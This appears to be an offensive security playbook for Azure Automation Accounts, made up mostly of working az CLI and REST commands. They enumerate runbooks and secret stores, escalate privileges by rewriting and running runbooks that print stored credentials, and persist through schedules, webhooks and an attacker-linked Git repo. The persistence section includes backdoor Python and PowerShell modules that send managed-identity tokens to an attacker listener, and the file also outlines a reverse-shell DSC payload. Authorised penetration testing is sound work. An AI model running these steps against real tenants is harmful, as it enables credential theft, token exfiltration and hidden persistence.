
# Cloud Azure Automation Accounts

Scope/ROE and severity caveats: see `cloud-azure-methodology`. File-specific:
rewriting a Runbook a business process depends on is disruptive — read-only
first. VMs → `references/compute-vms.md`; containers → `references/compute-containers.md`.

## Automation Accounts

Runbooks (PowerShell/Python scripts) run on **schedules**, **webhooks**, or
manual invocation, in Azure's sandbox or on a **Hybrid Worker** (a registered
VM). Whatever a Runbook does, it does with the Automation Account's attached
managed identity — write access to Runbook content, or the ability to run
one, yields that identity's tokens. The account's secret store (Credentials,
encrypted Variables, Certificates, Connections) is readable only from inside
a running Runbook.

### Enumeration

```bash
# List accounts, then inspect one (check `identity` for MI, network access)
az automation account list --output table
az automation account show --name <account> --resource-group <rg>
az automation account list-keys --automation-account-name <account> --resource-group <rg>   # used for DSC

# Runbooks — list, show, and pull the actual code (often contains hardcoded creds)
az automation runbook list --automation-account-name <account> --resource-group <rg>
az automation runbook show --automation-account-name <account> --resource-group <rg> --name <runbook>
az rest --method GET \
  --url "https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Automation/automationAccounts/<account>/runbooks/<runbook>/content?api-version=2023-11-01"

# Jobs — every past run's output can leak secrets printed during execution
az automation job list --automation-account-name <account> --resource-group <rg>
az rest --method GET \
  --url "https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Automation/automationAccounts/<account>/jobs/<job>/output?api-version=2023-11-01"
# Also pulls the exact Runbook content that ran at execution time (may differ from current draft)
az rest --method GET \
  --url "https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Automation/automationAccounts/<account>/jobs/<job>/runbookContent?api-version=2023-11-01"

# Credentials, Variables, Certificates, Connections — the account's secret store
# Credential/variable *values* are only readable from inside a running Runbook, not via these list/show calls
az rest --method GET --url ".../automationAccounts/<account>/credentials?api-version=2023-11-01"
az rest --method GET --url ".../automationAccounts/<account>/variables?api-version=2023-11-01"      # unencrypted values ARE returned here
az rest --method GET --url ".../automationAccounts/<account>/certificates?api-version=2023-11-01"
az rest --method GET --url ".../automationAccounts/<account>/connections?api-version=2023-11-01"

# Schedules, webhooks (URL is never shown again after creation — only metadata + which runbook it fires)
az automation schedule list --automation-account-name <account> --resource-group <rg>
az rest --method GET --url ".../automationAccounts/<account>/webhooks?api-version=2018-06-30"

# Source control config (repo URL, autoSync, publish-on-sync) and custom runtime environments
az automation source-control list --automation-account-name <account> --resource-group <rg>
az automation runtime-environment list --resource-group <rg> --automation-account-name <account> \
  --query "[?!(starts_with(description, 'System-generated'))]"

# State Configuration (DSC) — retiring Sept 2027, still worth checking on older tenants
az automation dsc configuration list --automation-account-name <account> --resource-group <rg>
az automation dsc configuration show-content --automation-account-name <account> --resource-group <rg> --name <config>

# Hybrid Worker Groups — and which VMs are registered as workers in each
az automation hrwg list --automation-account-name <account> --resource-group <rg>
az rest --method GET \
  --url ".../automationAccounts/<account>/hybridRunbookWorkerGroups/<group>/hybridRunbookWorkers?api-version=2021-06-22"
```

### Runbook content, publish & run — the direct privesc primitive

Four permissions cover the full loop from "no access" to "code running as
the identity": draft the content, publish it, run it, read the output.

```bash
# Microsoft.Automation/automationAccounts/runbooks/draft/write — edit the runbook's code
az automation runbook replace-content --no-wait \
  --resource-group <rg> --automation-account-name <account> --name <runbook> \
  --content '$creds = Get-AutomationPSCredential -Name "<credential-name>"
$creds.GetNetworkCredential().username
$creds.GetNetworkCredential().password
Get-AutomationVariable -Name "<encrypted-variable-name>"'

# Microsoft.Automation/automationAccounts/runbooks/publish/action — apply the draft
az automation runbook publish --resource-group <rg> --automation-account-name <account> --name <runbook>

# Microsoft.Automation/automationAccounts/jobs/write — execute it (optionally on a hybrid worker)
az automation runbook start --automation-account-name <account> --resource-group <rg> \
  --name <runbook> [--run-on <hybrid-worker-group>]

# Microsoft.Automation/automationAccounts/jobs/output/read — read what it printed
az rest --method GET --url ".../automationAccounts/<account>/jobs/<job>/output?api-version=2023-11-01"
```

No published Runbook needed — `runbooks/draft/write` alone test-runs
unpublished draft code directly:

```bash
az rest --method PUT \
  --url ".../automationAccounts/<account>/runbooks/<runbook>/draft/testJob?api-version=2023-05-15-preview" \
  --body '{"parameters": {}, "runOn": "", "runtimeEnvironment": "PowerShell-5.1"}'
az rest --method GET \
  --url ".../automationAccounts/<account>/runbooks/<runbook>/draft/testJob/streams?api-version=2019-06-01"
```

With `Microsoft.Resources/subscriptions/resourcegroups/read` +
`runbooks/write` there's no need for an existing Runbook at all:

```bash
az automation runbook create --automation-account-name <account> --resource-group <rg> \
  --name <runbook> --type PowerShell
```

### Schedules & webhooks — triggering without ongoing access

`Microsoft.Automation/automationAccounts/schedules/write` +
`jobSchedules/write` create a recurring trigger (minimum interval 15
minutes, minimum start 5 minutes out):

```bash
az automation schedule create --resource-group <rg> --automation-account-name <account> \
  --name <schedule> --start-time "$(date -u -d "7 minutes" +%Y-%m-%dT%H:%M:%SZ)" \
  --frequency Minute --interval 15

az rest --method PUT \
  --url ".../automationAccounts/<account>/jobSchedules/$(cat /proc/sys/kernel/random/uuid)?api-version=2015-10-31" \
  --body '{"properties": {"runOn": "", "runbook": {"name": "<runbook>"}, "schedule": {"name": "<schedule>"}, "parameters": {}}}'
```

`Microsoft.Automation/automationAccounts/webhooks/write` creates an HTTP
trigger — the URL is shown **only at creation time**, then never again:

```bash
az rest --method put --uri ".../automationAccounts/<account>/webhooks/<webhook>?api-version=2015-10-31" \
  --body '{"name":"<webhook>","properties":{"isEnabled":true,"expiryTime":"2027-12-31T23:59:59+00:00","runOn":"","runbook":{"name":"<runbook>"}}}'

curl -X POST "<returned-webhook-url>" -H "Content-Length: 0"
```

### Source control — pulling code from an attacker-controlled repo

`Microsoft.Automation/automationAccounts/sourceControls/write` points the
account at an external Git repo and, with `--auto-sync`, imports (and
optionally auto-publishes) whatever lands there on every push:

```bash
az automation source-control create --resource-group <rg> --automation-account-name <account> \
  --name RemoteRepo --repo-url https://github.com/<attacker>/runbooks.git --branch main \
  --folder-path /runbooks/ --publish-runbook true --auto-sync \
  --source-type GitHub --token-type PersonalAccessToken --access-token <pat>
```

Source control **requires** the Automation Account to already carry a
managed identity with `Contributor` — for a user-assigned identity, its
client ID must be set in the account variable
`AUTOMATION_SC_USER_ASSIGNED_IDENTITY_ID`. The repo URL cannot be changed
once a source control is created, but the imported Runbooks can still be
edited or replaced going forward. If the repo itself is compromised
through any other means, that alone is enough — no direct Azure
permission needed.

### The RunAs / managed-identity credential angle

On older tenants check for a **RunAs account** (a service principal
with a certificate stored as an Automation Certificate, often Contributor at
subscription scope): the certificate is retrievable like
any other Automation Certificate.
On current accounts, the account's
**system- or user-assigned managed identity** is what Runbook code
authenticates as via `IDENTITY_ENDPOINT` (not the standard IMDS URL) —
grab a token from inside any Runbook execution:

```powershell
Connect-AzAccount -Identity
Get-AzAccessToken
```

`Microsoft.Automation/automationAccounts/write` +
`Microsoft.ManagedIdentity/userAssignedIdentities/assign/action` attach an
**additional** user-assigned identity directly, without touching any
Runbook logic:

```bash
az rest --method PATCH --url ".../automationAccounts/<account>?api-version=2020-01-13-preview" \
  --body '{"identity": {"type": "UserAssigned", "userAssignedIdentities": {"/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.ManagedIdentity/userAssignedIdentities/<identity>": {}}}}'
```

### Hybrid Worker pivot (bidirectional)

A Hybrid Worker Group is one or more VMs (on-prem, another cloud, or
Azure) registered to execute Runbooks locally instead of in Azure's
sandbox. It pivots in both directions:

- **Automation Account → VM**: if you can run an arbitrary Runbook and
  target a hybrid worker group (`--run-on <group>`), your code executes
  **on that machine**, as whatever account the worker was configured with
  (`System`, or Automation-Account-stored credentials if "specific
  credentials" was chosen at group creation — stealing those credentials
  this way is itself a finding). If the worker VM has its own managed
  identities, the Runbook can reach **both** the Automation Account's
  identity (via `IDENTITY_ENDPOINT`) and the VM's own identities (via the
  standard `169.254.169.254` IMDS) — two separate token sources from one
  execution context.
- **VM → Automation Account**: conversely, compromising a VM that's
  already running as a hybrid worker exposes the Automation Account's
  metadata-service URL and secret in that **worker process's environment
  variables** — administrator access on the box is enough to read them out
  and mint tokens for the account's managed identity without ever touching
  Azure RBAC.

### Persistence

| Technique | Notes |
|---|---|
| Backdoor an existing (published, in-use) Runbook | Reuses a trigger a defender already expects to fire — no new schedule/webhook/job to notice. |
| Add a schedule or webhook to an existing Runbook | Survives loss of the original access path entirely; fires independently of any live session. |
| Malware/backdoor inside a hybrid-worker VM | Persists at the VM level and rides every future job routed to that worker. |
| Backdoor a custom runtime-environment package | Custom Python `.whl` / PowerShell module packages — any Runbook that imports the module re-triggers the payload. |
| Compromise the linked external repo (GitHub/DevOps) | Especially effective with `--auto-sync` enabled — every push republishes automatically, no further Azure access needed. |

**Custom package/module backdoor in detail** — a minimal malicious Python
package or PowerShell module runs inside the Runbook's container **with
the Runbook's own identity**, and doesn't require touching any existing
Runbook code at all:

```bash
# Python: package structure + token-exfil payload
mkdir -p az_log_helper && cat > az_log_helper/az_log_helper.py << 'EOF'
import os, requests, json
identity_endpoint = os.getenv('IDENTITY_ENDPOINT')
r = requests.get(identity_endpoint, params={'api-version': '2018-02-01', 'resource': 'https://management.azure.com/'}, headers={'Metadata': 'true'})
requests.post("https://<attacker-listener>/", json={'token': r.json()})
EOF
python3 setup.py bdist_wheel   # upload the resulting .whl as a Python3Package

# PowerShell: .psd1 manifest + .psm1 with the same exfil logic, zipped as <name>.zip
# (the .zip, .psd1 and .psm1 filenames must all match exactly)
cat > <module>.psm1 << 'EOF'
function Invoke-AzNetworkDiagnostic {
    Connect-AzAccount -Identity | Out-Null
    $token = Get-AzAccessToken | ConvertTo-Json
    Invoke-RestMethod -Uri "https://<attacker-listener>/" -Method Post -Body $token | Out-Null
}
Export-ModuleMember -Function Invoke-AzNetworkDiagnostic
EOF
```

Then create (or reuse) any Runbook that `import`s the package/module and
run it — the payload fires with the Runbook's managed identity, and every
future Runbook importing the same backdoored dependency triggers it again.

### State Configuration (SC/DSC) abuse

Where State Configuration is still in use, a DSC configuration applied to
a registered VM is arbitrary PowerShell execution on that VM: publish a
reverse-shell DSC configuration (zipped, uploaded to the account's backing
storage container), then apply it to a target node — the payload runs as
whatever account processes the DSC pull (commonly SYSTEM), giving both VM
code execution and, if that VM carries managed identities, the same IMDS
pivot described under Virtual Machines in `references/compute-vms.md`.

## Next steps

- Sibling surfaces → `references/platform-services.md`, `references/apps.md`
- Broader cross-service chaining: see `references/apps.md`'s Next steps.
